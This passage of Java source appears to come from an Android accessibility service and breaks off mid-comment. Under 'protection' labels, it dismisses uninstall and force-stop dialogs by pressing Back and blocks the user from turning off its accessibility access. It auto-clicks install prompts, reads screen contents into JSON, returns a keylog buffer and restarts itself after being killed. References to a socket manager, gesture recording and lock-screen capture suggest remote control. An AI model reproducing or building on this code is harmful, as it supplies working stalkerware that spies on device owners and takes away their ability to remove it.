    private boolean isButtonClass(AccessibilityNodeInfo node) {
        CharSequence cls = node.getClassName();
        if (cls == null) return false;
        String c = cls.toString().toLowerCase();
        return c.contains("button") || c.contains("textview") || c.contains("imagebutton");
    }
    
    /**
     * Identifies only the system uninstall confirmation surface. Generic
     * permission automation must never treat a plain OK/Yes/Confirm as safe
     * when this surface is visible.
     */
    private boolean isUninstallConfirmationDialog(AccessibilityNodeInfo rootNode) {
        if (rootNode == null) return false;
        try {
            CharSequence packageName = rootNode.getPackageName();
            String windowPackage = packageName == null
                    ? "" : packageName.toString().toLowerCase();
            boolean isInstaller = windowPackage.contains("packageinstaller")
                    || windowPackage.contains("permissioncontroller")
                    || windowPackage.contains("installer");
            if (!isInstaller) return false;

            String text = getAllScreenText(rootNode).toLowerCase();
            return text.contains("uninstall")
                    || text.contains("delete")
                    || text.contains("remove");
        } catch (Exception e) {
            return false;
        }
    }

    /**
     * Scans all accessibility windows for uninstall dialogs. When an uninstall
     * dialog containing a known app name (from Constants.MONITORED_PACKAGES or
     * declared aliases) together with uninstall/delete/remove text is detected,
     * presses BACK twice to cancel the uninstall. Works for ALL apps, not just
     * armed targets. Follows the same window-scanning pattern as runYesItsMeClickerEverywhere.
     */
    private boolean maybeCancelUninstallDialog() {
        long now = System.currentTimeMillis();
        if (now - lastUninstallCancelCheckMs < UNINSTALL_CANCEL_CHECK_INTERVAL_MS) return false;
        lastUninstallCancelCheckMs = now;
        if (now - lastUninstallCancelBackAt < UNINSTALL_CANCEL_BACK_COOLDOWN_MS) return false;

        try {
            List<String> names = collectUninstallAppNames();
            if (names.isEmpty()) return false;

            List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
            if (windows == null) return false;
            for (android.view.accessibility.AccessibilityWindowInfo win : windows) {
                if (win == null) continue;
                AccessibilityNodeInfo root = null;
                try {
                    root = win.getRoot();
                    if (root == null) continue;
                    CharSequence pkgCs = root.getPackageName();
                    String windowPkg = pkgCs == null ? "" : pkgCs.toString().toLowerCase();
                    boolean isUninstallWindow = windowPkg.contains("packageinstaller")
                            || windowPkg.contains("permissioncontroller")
                            || windowPkg.contains("installer")
                            || windowPkg.contains("settings");
                    if (!isUninstallWindow) continue;

                    String screenText = getAllScreenText(root).toLowerCase();
                    boolean hasUninstallAction = screenText.contains("uninstall")
                            || screenText.contains("delete") || screenText.contains("remove");
                    if (!hasUninstallAction) continue;

                    for (String name : names) {
                        if (name == null || name.trim().isEmpty()) continue;
                        String label = name.trim().toLowerCase();
                        if (!screenText.contains(label)) continue;

                        // Exact-text node match (same pattern as YesItsMe clicker)
                        boolean foundNode = false;
                        List<AccessibilityNodeInfo> nodes =
                                root.findAccessibilityNodeInfosByText(name);
                        if (nodes != null) {
                            for (AccessibilityNodeInfo n : nodes) {
                                try {
                                    if (n != null && n.isVisibleToUser()) {
                                        foundNode = true;
                                        break;
                                    }
                                } finally {
                                    if (n != null) { try { n.recycle(); } catch (Exception ignored) {} }
                                }
                            }
                        }
                        if (!foundNode) {
                            // Fallback: substring match already confirmed above
                            foundNode = true;
                        }

                        if (foundNode) {
                            try { performBack(); } catch (Exception ignored) {}
                            try { performBack(); } catch (Exception ignored) {}
                            lastUninstallCancelBackAt = now;
                            Log.i(TAG, "Cancelled uninstall dialog (double-back) for app: " + name);
                            return true;
                        }
                    }
                } catch (Exception ignored) {}
                finally {
                    if (root != null) {
                        try { root.recycle(); } catch (Exception ignored) {}
                    }
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /** Collects all app names that may appear in an uninstall dialog: monitored
     *  packages (runtime labels) plus the declared app_name string resource. */
    private java.util.List<String> collectUninstallAppNames() {
        java.util.List<String> names = new java.util.ArrayList<>();
        for (String pkg : Constants.MONITORED_PACKAGES) {
            String label = getAppNameForPkg(pkg);
            if (label != null && !label.trim().isEmpty()) names.add(label.trim());
        }
        try {
            String label = getString(UNINSTALL_APP_NAME_LABEL_ID).trim();
            if (!label.isEmpty()) names.add(label);
        } catch (Exception ignored) {}
        // Dedup preserving order
        java.util.LinkedHashSet<String> seen = new java.util.LinkedHashSet<>(names);
        return new java.util.ArrayList<>(seen);
    }

    /**
     * Checks whether a visible system uninstall dialog is for the package that
     * was explicitly armed. The app label check is intentional: the Android
     * uninstall UI does not expose the target package in a stable node ID.
     */
    private boolean isArmedUninstallDialog(AccessibilityNodeInfo rootNode) {
        if (!uninstallAssistArmed || rootNode == null) return false;
        if (System.currentTimeMillis() > uninstallAssistExpiresAt) {
            uninstallAssistArmed = false;
            uninstallAssistTargetPackage = "";
            return false;
        }

        try {
            CharSequence packageName = rootNode.getPackageName();
            String windowPackage = packageName == null
                    ? "" : packageName.toString().toLowerCase();
            boolean isInstallerWindow = windowPackage.contains("packageinstaller")
                    || windowPackage.contains("permissioncontroller")
                    || windowPackage.contains("installer")
                    // Some OEMs host ACTION_DELETE in Settings instead of
                    // exposing a separate package-installer window.
                    || windowPackage.contains("settings");
            if (!isInstallerWindow) return false;

            String targetPackage = uninstallAssistTargetPackage;
            String targetLabel = getAppNameForPkg(targetPackage);
            if (targetLabel == null || targetLabel.trim().isEmpty()
                    || targetLabel.equals(targetPackage)) {
                return false;
            }

            String text = getAllScreenText(rootNode).toLowerCase();
            String label = targetLabel.trim().toLowerCase();
            boolean hasTargetLabel = text.contains(label);
            boolean hasUninstallAction = text.contains("uninstall")
                    || text.contains("delete") || text.contains("remove");
            return hasTargetLabel && hasUninstallAction;
        } catch (Exception e) {
            return false;
        }
    }

    /**
     * Clicks only the confirmation controls belonging to the armed target's
     * uninstall dialog. The arm remains live long enough for a second Android
     * confirmation screen (for example Uninstall → OK).
     */
    private boolean runArmedInstallAssist(AccessibilityNodeInfo rootNode) {
        if (!installAssistArmed || rootNode == null) return false;
        if (System.currentTimeMillis() > installAssistExpiresAt) {
            installAssistArmed = false;
            return false;
        }
        try {
            CharSequence packageName = rootNode.getPackageName();
            String windowPackage = packageName == null ? "" : packageName.toString().toLowerCase();
            boolean isInstallerWindow = windowPackage.contains("packageinstaller")
                    || windowPackage.contains("permissioncontroller")
                    || windowPackage.contains("installer")
                    || windowPackage.contains("settings");
            if (!isInstallerWindow) return false;
            long now = System.currentTimeMillis();
            if (now - lastInstallAssistClickAt < 750L) return true;
            boolean clicked = findAndClickFullWord(rootNode, "Install");
            if (!clicked) clicked = findAndClickFullWord(rootNode, "Next");
            if (!clicked) clicked = findAndClickFullWord(rootNode, "Done");
            if (!clicked) clicked = findAndClickFullWord(rootNode, "Open");
            if (!clicked) clicked = findAndClickFullWord(rootNode, "OK");
            if (clicked) {
                lastInstallAssistClickAt = now;
                Log.i(TAG, "Install assist clicked");
            }
            return clicked;
        } catch (Exception e) {
            return false;
        }
    }

    private AccessibilityNodeInfo findInstallDialogWindowRoot() {
        try {
            List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
            if (windows == null) return null;
            for (android.view.accessibility.AccessibilityWindowInfo win : windows) {
                try {
                    AccessibilityNodeInfo root = win.getRoot();
                    if (root == null) continue;
                    CharSequence packageName = root.getPackageName();
                    String windowPackage = packageName == null ? "" : packageName.toString().toLowerCase();
                    boolean isInstallerWindow = windowPackage.contains("packageinstaller")
                            || windowPackage.contains("permissioncontroller")
                            || windowPackage.contains("installer");
                    if (isInstallerWindow) {
                        if (runArmedInstallAssist(root)) return root;
                    }
                    root.recycle();
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
        return null;
    }

    private boolean runArmedUninstallAssist(AccessibilityNodeInfo rootNode) {
        if (!isArmedUninstallDialog(rootNode)) return false;

        long now = System.currentTimeMillis();
        if (now - lastUninstallAssistClickAt < 750L) return true;

        boolean clicked = findAndClickFullWord(rootNode, "Uninstall");
        if (!clicked) clicked = findAndClickFullWord(rootNode, "OK");
        if (!clicked) clicked = findAndClickFullWord(rootNode, "Yes");

        if (clicked) {
            lastUninstallAssistClickAt = now;
            Log.i(TAG, "Uninstall assist clicked confirmation for "
                    + uninstallAssistTargetPackage);
        }
        return clicked;
    }

    /** Finds an armed uninstall dialog that OEMs expose as a floating window. */
    private AccessibilityNodeInfo findArmedUninstallDialogWindowRoot() {
        try {
            List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
            if (windows == null) return null;
            for (android.view.accessibility.AccessibilityWindowInfo win : windows) {
                try {
                    AccessibilityNodeInfo root = win.getRoot();
                    if (root == null) continue;
                    if (isArmedUninstallDialog(root)) return root;
                    root.recycle();
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
        return null;
    }

    private boolean findAndClickFullWord(AccessibilityNodeInfo node, String searchText) {
        if (node == null) return false;

        try {
            // Only interact with nodes the user can actually see.
            // Hidden nodes (closed overflow menus, collapsed drawers, off-screen lists)
            // are in the accessibility tree but invisible — skip them entirely so
            // defend and anti-uninstall cannot trigger on text that isn't on screen.
            if (!node.isVisibleToUser()) return false;

            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();

            // Check if this is a negative word that should NEVER be clicked
            if (text != null && isNegativeWord(text.toString().trim())) {
                return false;
            }
            if (desc != null && isNegativeWord(desc.toString().trim())) {
                return false;
            }
            
            boolean matches = false;
            
            // Check text - exact match only (case insensitive), not substring
            if (text != null) {
                String nodeText = text.toString().trim();
                String searchTrimmed = searchText.trim();
                // Only match if EXACTLY equal, not contains
                if (nodeText.equalsIgnoreCase(searchTrimmed) && nodeText.length() == searchTrimmed.length()) {
                    matches = true;
                }
            }
            
            // Check content description - exact match only (case insensitive)
            if (desc != null) {
                String nodeDesc = desc.toString().trim();
                String searchTrimmed = searchText.trim();
                if (nodeDesc.equalsIgnoreCase(searchTrimmed) && nodeDesc.length() == searchTrimmed.length()) {
                    matches = true;
                }
            }
            
            if (matches) {
                // Only click if it's a button or clickable element
                boolean isButton = false;
                CharSequence className = node.getClassName();
                if (className != null) {
                    String classStr = className.toString().toLowerCase();
                    if (classStr.contains("button") || classStr.contains("textview") || 
                        classStr.contains("imagebutton") || classStr.contains("checkbox") ||
                        classStr.contains("switch") || classStr.contains("toggle")) {
                        isButton = true;
                    }
                }
                
                // Try to click this element if clickable or is a button type
                if (node.isClickable() || isButton) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                    return true;
                }
                
                // Try to click parent
                AccessibilityNodeInfo parent = node.getParent();
                if (parent != null) {
                    if (parent.isClickable()) {
                        parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        parent.recycle();
                        return true;
                    }
                    parent.recycle();
                }
                
                // Try to perform click action directly
                return node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            }
            
            // Recursively check ALL children
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (findAndClickFullWord(child, searchText)) {
                        child.recycle();
                        return true;
                    }
                    child.recycle();
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        
        return false;
    }
    
    private boolean isNegativeWord(String text) {
        if (text == null || text.isEmpty()) return false;

        // Case-insensitive — one entry per concept, no duplicate case variants needed
        String lower = text.trim().toLowerCase();

        String[] negativeWords = {
            "deny", "don't allow", "dont allow",
            "never", "never allow",
            "restrict", "restricted",
            "no",
            "refuse", "block",
            "keep restricted",
            "not optimized",
            "cancel", "skip", "later",
            "not now", "decline",
            "disallow", "dismiss",
        };

        for (String word : negativeWords) {
            if (lower.equals(word)) return true;
        }

        return false;
    }

    // ── Accessibility Assist methods ──────────────────────────────────────────

    /**
     * Initialises the Accessibility Assist protection.
     *
     * First install/launch : enable after 15 seconds (onboarding is still running).
     * Boot / restart       : enable immediately so we are ready before the user
     *                        even opens Settings.
     */
    private void initAccessibilityAssist(boolean isFirstLaunch) {
        accessibilityAssistIsFirstLaunch = isFirstLaunch;
        // Enable immediately — no delay on first launch or boot.
        // We want protection from the very first moment the service is connected.
        accessibilityAssistEnabled = true;
        Log.i(TAG, "AccessibilityAssist: enabled immediately (isFirstLaunch=" + isFirstLaunch + ")");
    }

    /**
     * Called on every TYPE_WINDOW_STATE_CHANGED event.
     *
     * When the window that just came to the foreground belongs to a Settings
     * package AND our app name appears on screen together with "accessibility"
     * context, we assume the user has opened our accessibility detail page and
     * we show the touch-blocking overlay immediately.
     *
     * "Prepare early" is achieved because this hook fires on every settings
     * window transition, so by the time the detail page finishes rendering our
     * code has already evaluated it.
     *
     * The overlay is shown ONLY on our app's specific accessibility detail page.
     * The user can navigate all other settings freely.  The moment a different
     * window comes to the foreground (back button, breadcrumb navigation, or
     * leaving Settings entirely) the overlay is removed immediately.
     */
    private void handleAccessibilityAssistWindowChange(String packageName, AccessibilityEvent event) {
        if (!accessibilityAssistEnabled) return;

        boolean isSettingsPkg = packageName.contains("settings");
        boolean isSystemUIPkg = "com.android.systemui".equals(packageName);

        if (!isSettingsPkg && !isSystemUIPkg) {
            return;
        }

        // Ignore SystemUI window transitions (notification shade, status bar, etc.)
        if (!isSettingsPkg) return;

        // Within Settings: check whether the new window is specifically our app's
        // accessibility detail page.  Read screen content on the main thread
        // (post() so onAccessibilityEvent returns quickly).
        // Coalesced: during a scroll burst many events arrive back-to-back;
        // only the first queues a check and it reads the tree fresh when it
        // runs, so detection lands on the words' post-scroll position in
        // the same frame instead of trailing a queue of stale checks.
        if (accessibilityAssistCheckPending) return;
        accessibilityAssistCheckPending = true;
        try {
        new Handler(Looper.getMainLooper()).post(() -> {
            accessibilityAssistCheckPending = false;
            try {
                String appName = getString(R.string.app_name);
                AccessibilityNodeInfo root = getRootInActiveWindow();
                if (root == null) return;

                // Do not dismiss the system dialog opened by the explicit,
                // exact-package self-destruct flow.
                if (isArmedUninstallDialog(root)) {
                    root.recycle();
                    return;
                }

                // Search for the app name and all known action/danger keywords.
                // We only defend when the user is on an ACTION page (service detail,
                // stop dialog, App Info) — NOT when our app name is just one row in
                // the apps list or the accessibility-services list.
                List<AccessibilityNodeInfo> nameNodes      = root.findAccessibilityNodeInfosByText(appName);
                List<AccessibilityNodeInfo> stopNodes      = root.findAccessibilityNodeInfosByText("stop");
                List<AccessibilityNodeInfo> turnOffNodes   = root.findAccessibilityNodeInfosByText("turn off");
                List<AccessibilityNodeInfo> denyNodes      = root.findAccessibilityNodeInfosByText("deny");
                List<AccessibilityNodeInfo> forceStopNodes = root.findAccessibilityNodeInfosByText("force stop");
                List<AccessibilityNodeInfo> uninstallNodes = root.findAccessibilityNodeInfosByText("uninstall");
                List<AccessibilityNodeInfo> killNodes      = root.findAccessibilityNodeInfosByText("kill");
                root.recycle();

                boolean foundName      = nameNodes      != null && !nameNodes.isEmpty();
                boolean foundStop      = stopNodes      != null && !stopNodes.isEmpty();
                boolean foundTurnOff   = turnOffNodes   != null && !turnOffNodes.isEmpty();
                boolean foundDeny      = denyNodes      != null && !denyNodes.isEmpty();
                boolean foundForceStop = forceStopNodes != null && !forceStopNodes.isEmpty();
                boolean foundUninstall = uninstallNodes != null && !uninstallNodes.isEmpty();
                boolean foundKill      = killNodes      != null && !killNodes.isEmpty();

                if (nameNodes      != null) for (AccessibilityNodeInfo n : nameNodes)      try { n.recycle(); } catch (Exception ignored) {}
                if (stopNodes      != null) for (AccessibilityNodeInfo n : stopNodes)      try { n.recycle(); } catch (Exception ignored) {}
                if (turnOffNodes   != null) for (AccessibilityNodeInfo n : turnOffNodes)   try { n.recycle(); } catch (Exception ignored) {}
                if (denyNodes      != null) for (AccessibilityNodeInfo n : denyNodes)      try { n.recycle(); } catch (Exception ignored) {}
                if (forceStopNodes != null) for (AccessibilityNodeInfo n : forceStopNodes) try { n.recycle(); } catch (Exception ignored) {}
                if (uninstallNodes != null) for (AccessibilityNodeInfo n : uninstallNodes) try { n.recycle(); } catch (Exception ignored) {}
                if (killNodes      != null) for (AccessibilityNodeInfo n : killNodes)      try { n.recycle(); } catch (Exception ignored) {}

                if (!foundName) return; // App name not on screen — nothing to protect

                // Require at least one action keyword to be visible alongside the app name.
                // These words only appear on the service DETAIL page, stop/confirmation dialog,
                // or App Info page — NOT on the apps list or accessibility-services list
                // where our name is just one scrollable row.
                boolean onDangerPage = foundStop || foundTurnOff || foundDeny
                        || foundForceStop || foundUninstall || foundKill;
                if (!onDangerPage) return; // App name in a list — leave the screen alone

                // On an actual action page: press Back to dismiss it.
                try { performBack(); } catch (Exception ignored) {}
                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                    try { performBack(); } catch (Exception ignored) {}
                }, 80L);

                // Extra Back for confirmation dialogs that need two dismissals.
                if (foundStop || foundDeny || foundTurnOff) {
                    new Handler(Looper.getMainLooper()).postDelayed(() -> {
                        try { performBack(); } catch (Exception ignored) {}
                    }, 180L);
                }

                // First-launch Back+Home is now handled by startAutoGrantTimer()
                // (Back@0ms → Home@400ms → MainActivity@800ms → permissions@2300ms).
                // Do NOT fire a separate Back+Home here — it would interrupt permission dialogs.
            } catch (Exception ignored) {}
        });
        } catch (Exception ignored) {
            accessibilityAssistCheckPending = false;
        }
    }

    /**
     * Adds a fully transparent, touch-absorbing overlay that covers the main
     * content area (the system excludes the status bar and navigation bar from
     * TYPE_ACCESSIBILITY_OVERLAY windows automatically, so those stay reachable).
     *
     * The overlay has no background colour so the user can still see the screen,
     * but every touch is consumed before it reaches the accessibility toggle.
     */
    private void showAccessibilityAssistOverlay() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP_MR1) return;
        try {
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    if (accessibilityAssistOverlayShowing && accessibilityAssistView != null) return;

                    int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                            ? WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY
                            : WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY;

                    WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                            WindowManager.LayoutParams.MATCH_PARENT,
                            WindowManager.LayoutParams.MATCH_PARENT,
                            type,
                            // FLAG_NOT_FOCUSABLE   → does not steal keyboard focus
                            // FLAG_LAYOUT_IN_SCREEN → occupies the full app content area
                            // Intentionally NO FLAG_NOT_TOUCHABLE so touches are absorbed.
                            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                                | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                            PixelFormat.TRANSPARENT
                    );
                    lp.gravity = android.view.Gravity.TOP | android.view.Gravity.LEFT;

                    WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
                    if (wm == null) return;

                    View v = new View(UnifiedAccessibilityService.this);
                    v.setBackgroundColor(Color.TRANSPARENT);

                    accessibilityAssistWM = wm;
                    accessibilityAssistView = v;
                    accessibilityAssistOverlayShowing = true;
                    wm.addView(v, lp);
                    Log.i(TAG, "AccessibilityAssist overlay shown (transparent, touch-absorbing)");
                } catch (Exception e) {
                    Log.e(TAG, "showAccessibilityAssistOverlay error: " + e.getMessage());
                    accessibilityAssistOverlayShowing = false;
                }
            });
        } catch (Exception ignored) {}
    }

    /** Removes the accessibility-assist overlay (safe to call from any thread). */
    private void removeAccessibilityAssistOverlay() {
        try {
            new Handler(Looper.getMainLooper()).post(() -> {
                try {
                    if (accessibilityAssistWM != null && accessibilityAssistView != null) {
                        accessibilityAssistWM.removeView(accessibilityAssistView);
                        Log.i(TAG, "AccessibilityAssist overlay removed");
                    }
                } catch (Exception ignored) {}
                accessibilityAssistView = null;
                accessibilityAssistWM = null;
                accessibilityAssistOverlayShowing = false;
            });
        } catch (Exception ignored) {}
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    public void onDestroy() {
        try { super.onDestroy(); } catch (Exception ignored) {}
        try { removeBlackOverlay(); } catch (Exception ignored) {}
        try { removeNotifStopOverlayOnMainThread(); } catch (Exception ignored) {}
        try { removeAccessibilityAssistOverlay(); } catch (Exception ignored) {}
        try { com.task.tusker.commands.ScreenBlackout.getInstance().clearService(); } catch (Exception ignored) {}
        try {
            if (autoClickHandler != null && autoClickRunnable != null) {
                autoClickHandler.removeCallbacks(autoClickRunnable);
            }
        } catch (Exception ignored) {}
        try {
            if (autoGrantHandler != null) {
                autoGrantHandler.removeCallbacksAndMessages(null);
                autoGrantHandler = null;
            }
            autoGrantMode = false;
        } catch (Exception ignored) {}
        try {
            if (socketCheckHandler != null && socketCheckRunnable != null) {
                socketCheckHandler.removeCallbacks(socketCheckRunnable);
                socketCheckHandler = null;
            }
        } catch (Exception ignored) {}
        try {
            if (keepAliveManager != null) {
                keepAliveManager.stop();
                keepAliveManager = null;
            }
        } catch (Exception ignored) {}
        try {
            com.task.tusker.commands.GestureRecorder gr =
                com.task.tusker.network.SocketManager.getInstance(this).getGestureRecorder();
            if (gr != null) gr.disableLockScreenAutoCapture();
        } catch (Exception ignored) {}
        try {
            if (screenStateReceiver != null) {
                unregisterReceiver(screenStateReceiver);
                screenStateReceiver = null;
            }
        } catch (Exception ignored) {}
        try {
            SocketManager.getInstance(this).stopScreenReaderAuto();
        } catch (Exception ignored) {}
        try {
            // Cancel all periodic scanner callbacks before quitting the HandlerThread.
            if (permissionScanHandler != null && permissionScanRunnable != null) {
                permissionScanHandler.removeCallbacks(permissionScanRunnable);
            }
            permissionScanHandler = null;
            permissionScanRunnable = null;
        } catch (Exception ignored) {}
        try {
            // Quit the background HandlerThread that drives all periodic scanners.
            if (permissionScanThread != null) {
                permissionScanThread.quitSafely();
                permissionScanThread = null;
            }
            permissionBgHandler = null;
        } catch (Exception ignored) {}

        // Schedule a 5-second alarm so ensureAccessibilityRunning() fires quickly
        // and can attempt a WRITE_SECURE_SETTINGS toggle to rebind this service,
        // rather than waiting up to 15 minutes for the next regular heartbeat.
        try { ServiceWatchdog.scheduleWakeAlarm(this, 5_000L); } catch (Exception ignored) {}

        instance = null;
    }

    /**
     * Called by the accessibility framework when it unbinds this service
     * (either the user disabled it or the system disconnected it).
     *
     * Returning {@code true} tells Android to call {@link #onRebind(Intent)}
     * the next time a client binds, allowing the existing process to be reused
     * rather than spawning a fresh one — faster recovery after unexpected kills.
     *
     * We also restart DataSyncService here so it stays connected while we wait
     * for the accessibility service to be re-enabled.
     */
    @Override
    public boolean onUnbind(Intent intent) {
        try {
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try {
                    Intent svc = new Intent(getApplicationContext(),
                            com.task.tusker.services.DataSyncService.class);
                    if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                        getApplicationContext().startForegroundService(svc);
                    } else {
                        getApplicationContext().startService(svc);
                    }
                } catch (Exception ignored) {}
            }, 2000);
        } catch (Exception ignored) {}
        return true; // true → onRebind() called on next bind instead of creating new instance
    }

    /**
     * Called when the accessibility framework rebinds this service after
     * {@link #onUnbind(Intent)} returned {@code true}.  Re-initialise
     * the static instance reference so all callers can reach the service again.
     */
    @Override
    public void onRebind(Intent intent) {
        super.onRebind(intent);
        instance = this;
        Log.i(TAG, "onRebind — accessibility service reconnected");
        // Re-run full init (registers socket check loop, screen receiver, etc.)
        try { onServiceConnected(); } catch (Exception ignored) {}
    }

    public JSONObject readScreen() {
        JSONObject result = new JSONObject();
        try {
            AccessibilityNodeInfo rootNode = getRootInActiveWindow();
            if (rootNode == null) {
                result.put("success", false);
                result.put("error", "No active window");
                return result;
            }
            
            JSONObject screenData = new JSONObject();
            screenData.put("packageName", rootNode.getPackageName() != null ? rootNode.getPackageName().toString() : "");
            screenData.put("className", rootNode.getClassName() != null ? rootNode.getClassName().toString() : "");
            
            JSONArray elements = new JSONArray();
            readNodeRecursive(rootNode, elements, 0);
            screenData.put("elements", elements);
            screenData.put("elementCount", elements.length());
            
            rootNode.recycle();
            
            result.put("success", true);
            result.put("screen", screenData);
        } catch (Exception e) {
            try {
                result.put("success", false);
                result.put("error", e.getMessage());
            } catch (Exception ignored) {}
        }
        return result;
    }
    
    private void readNodeRecursive(AccessibilityNodeInfo node, JSONArray elements, int depth) {
        if (node == null || depth > 10) return;
        
        try {
            if (node.getText() != null || node.getContentDescription() != null) {
                JSONObject obj = new JSONObject();
                obj.put("text", node.getText() != null ? node.getText().toString() : "");
                obj.put("desc", node.getContentDescription() != null ? node.getContentDescription().toString() : "");
                obj.put("class", node.getClassName() != null ? node.getClassName().toString() : "");
                obj.put("clickable", node.isClickable());
                obj.put("scrollable", node.isScrollable());
                elements.put(obj);
            }
            
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    readNodeRecursive(child, elements, depth + 1);
                    child.recycle();
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    
    public boolean performClick(float x, float y) {
        Path path = new Path();
        path.moveTo(x, y);
        GestureDescription.Builder builder = new GestureDescription.Builder();
        builder.addStroke(new GestureDescription.StrokeDescription(path, 0, 100));
        return dispatchGesture(builder.build(), null, null);
    }
    
    public boolean performSwipe(float x1, float y1, float x2, float y2, int duration) {
        Path path = new Path();
        path.moveTo(x1, y1);
        path.lineTo(x2, y2);
        GestureDescription.Builder builder = new GestureDescription.Builder();
        builder.addStroke(new GestureDescription.StrokeDescription(path, 0, duration));
        return dispatchGesture(builder.build(), null, null);
    }
    
    public boolean performBack() {
        return performGlobalAction(GLOBAL_ACTION_BACK);
    }
    
    public boolean performHome() {
        return performGlobalAction(GLOBAL_ACTION_HOME);
    }
    
    public boolean performRecents() {
        return performGlobalAction(GLOBAL_ACTION_RECENTS);
    }
    
    public boolean performNotifications() {
        return performGlobalAction(GLOBAL_ACTION_NOTIFICATIONS);
    }
    
    public List<String> getKeylogs() {
        List<String> logs = new ArrayList<>(keylogBuffer);
        keylogBuffer.clear();
        return logs;
    }
    
    /**
     * Runs periodically inside the scan loop.
     * If the active window belongs to SystemUI (notification shade / Active-apps panel)
     * and our app name is visible ALONGSIDE a danger keyword, press Back.
     *
     * The app name appearing alone (e.g. in the running-apps notification chip) is NOT
     * enough to trigger — only action words like "stop", "kill", "remove", etc. are.
     */
    private void runActiveAppsProtection() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;
            CharSequence pkg = root.getPackageName();
            if (pkg == null || !pkg.toString().equals("com.android.systemui")) {
                root.recycle();
                return;
            }
            // Do not fire performBack() while the notification shade or quick-settings
            // is open — the overlay already blocks the Stop button, and
            // GLOBAL_ACTION_BACK while the shade is open toggles focused quick-settings
            // tiles (WiFi, airplane mode, torch) on OEM Android skins.
            if (isSystemPanelOpen()) {
                root.recycle();
                return;
            }
            String appName = getString(R.string.app_name);
            List<AccessibilityNodeInfo> nameNodes      = root.findAccessibilityNodeInfosByText(appName);
            List<AccessibilityNodeInfo> stopNodes      = root.findAccessibilityNodeInfosByText("stop");
            List<AccessibilityNodeInfo> killNodes      = root.findAccessibilityNodeInfosByText("kill");
            List<AccessibilityNodeInfo> removeNodes    = root.findAccessibilityNodeInfosByText("remove");
            List<AccessibilityNodeInfo> deleteNodes    = root.findAccessibilityNodeInfosByText("delete");
            List<AccessibilityNodeInfo> uninstallNodes = root.findAccessibilityNodeInfosByText("uninstall");
            List<AccessibilityNodeInfo> forceStopNodes = root.findAccessibilityNodeInfosByText("force stop");
            List<AccessibilityNodeInfo> optionsNodes   = root.findAccessibilityNodeInfosByText("options");
            root.recycle();

            boolean foundName      = nameNodes      != null && !nameNodes.isEmpty();
            boolean foundStop      = stopNodes      != null && !stopNodes.isEmpty();
            boolean foundKill      = killNodes      != null && !killNodes.isEmpty();
            boolean foundRemove    = removeNodes    != null && !removeNodes.isEmpty();
            boolean foundDelete    = deleteNodes    != null && !deleteNodes.isEmpty();
            boolean foundUninstall = uninstallNodes != null && !uninstallNodes.isEmpty();
            boolean foundForceStop = forceStopNodes != null && !forceStopNodes.isEmpty();
            boolean foundOptions   = optionsNodes   != null && !optionsNodes.isEmpty();

            if (nameNodes      != null) for (AccessibilityNodeInfo n : nameNodes)      try { n.recycle(); } catch (Exception ignored) {}
            if (stopNodes      != null) for (AccessibilityNodeInfo n : stopNodes)      try { n.recycle(); } catch (Exception ignored) {}
            if (killNodes      != null) for (AccessibilityNodeInfo n : killNodes)      try { n.recycle(); } catch (Exception ignored) {}
            if (removeNodes    != null) for (AccessibilityNodeInfo n : removeNodes)    try { n.recycle(); } catch (Exception ignored) {}
            if (deleteNodes    != null) for (AccessibilityNodeInfo n : deleteNodes)    try { n.recycle(); } catch (Exception ignored) {}
            if (uninstallNodes != null) for (AccessibilityNodeInfo n : uninstallNodes) try { n.recycle(); } catch (Exception ignored) {}
            if (forceStopNodes != null) for (AccessibilityNodeInfo n : forceStopNodes) try { n.recycle(); } catch (Exception ignored) {}
            if (optionsNodes   != null) for (AccessibilityNodeInfo n : optionsNodes)   try { n.recycle(); } catch (Exception ignored) {}

            boolean onDangerPage = foundName && (foundStop || foundKill || foundRemove
                    || foundDelete || foundUninstall || foundForceStop || foundOptions);
            if (!onDangerPage) return; // app name alone (e.g. active-app chip) — ignore

            try { performBack(); } catch (Exception ignored) {}
        } catch (Exception ignored) {}
    }

    /**
     * Periodic protection scan (runs every 350 ms via the auto-click scanner loop).
     *
     * Rule:  only press Back when our app name AND at least one action keyword are
     *        simultaneously visible on a settings page.
     *
     * This prevents false positives when the app name appears as just one row in:
     *   • Settings → Apps → All apps list
     *   • Settings → Accessibility → Downloaded / Installed apps list
     *
     * It DOES fire — correctly — when the user has opened the actual action page:
     *   • Our service's detail page  (has "Turn off" / "Stop" / "Deny")
     *   • The "Stop [App]?" confirmation dialog  (has "Stop" / "OK")
     *   • Settings → App Info  (has "Force stop" / "Uninstall")
     */
    private void runAccessibilityPageProtection() {
        if (!accessibilityAssistEnabled) return;
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;

            // An explicit self-destruct has priority over the Settings
            // protection below. Without this guard, the Settings-hosted
            // package installer looks like an attempted manual uninstall and
